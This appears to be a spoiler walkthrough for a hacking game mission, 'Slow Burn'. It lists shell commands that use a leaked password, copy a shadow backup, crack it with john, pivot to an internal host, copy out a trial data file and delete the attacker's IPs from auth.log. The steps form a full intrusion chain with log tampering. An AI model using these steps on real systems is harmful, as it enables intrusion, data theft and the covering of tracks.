# Walkthrough: Slow Burn

Spoilers. Contract: [03-slow-burn.yaml](03-slow-burn.yaml). Deadline: 24h.

`# pw:` marks the password to type when asked.

## Get into the web server

A comment in the front page's source points to a deploy log, which holds the
password.

```sh
curl http://192.0.2.30/
curl http://192.0.2.30/build/deploy.log
ssh deploy@192.0.2.30                               # pw: k3strel-Deploy-41
```

## Find the archive and the hashes

The notes say the archive is the machine contacted most. Counting the transfer
log gives `mreyes@10.0.4.7`.

```sh
cat notes.txt
cat /var/log/transfers.log | cut -d ' ' -f 4 | sort | uniq -c | sort -rn
cat /var/backups/shadow.bak
exit
```

## Crack the hash

This takes 9 of your 24 hours, but makes no noise. `common.txt` is quicker, but
does not hold the password. The `ops` hash never falls, and you don't need it.

```sh
scp deploy@192.0.2.30:/var/backups/shadow.bak .     # pw: k3strel-Deploy-41
john --wordlist=/usr/share/wordlists/rockyou.txt shadow.bak
```

## Take the trial

Only kestrel-web can reach the archive, so copy the file there first. The
archive logged kestrel-web's inside address, `10.0.4.2`, so clear that one.

```sh
ssh deploy@192.0.2.30                               # pw: k3strel-Deploy-41
ssh mreyes@10.0.4.7                                 # pw: sunflower88
ls /data/trials
exit
scp mreyes@10.0.4.7:/data/trials/trial-7.csv .      # pw: sunflower88
ssh mreyes@10.0.4.7                                 # pw: sunflower88
sed -i '/10.0.4.2/d' /var/log/auth.log
exit
exit
```

## Bring it home and clean up

Clear kestrel-web's log last: `scp` is logged as a login too.

```sh
scp deploy@192.0.2.30:trial-7.csv .                 # pw: k3strel-Deploy-41
ssh deploy@192.0.2.30                               # pw: k3strel-Deploy-41
sed -i '/198.51.100.99/d' /var/log/auth.log
exit
```
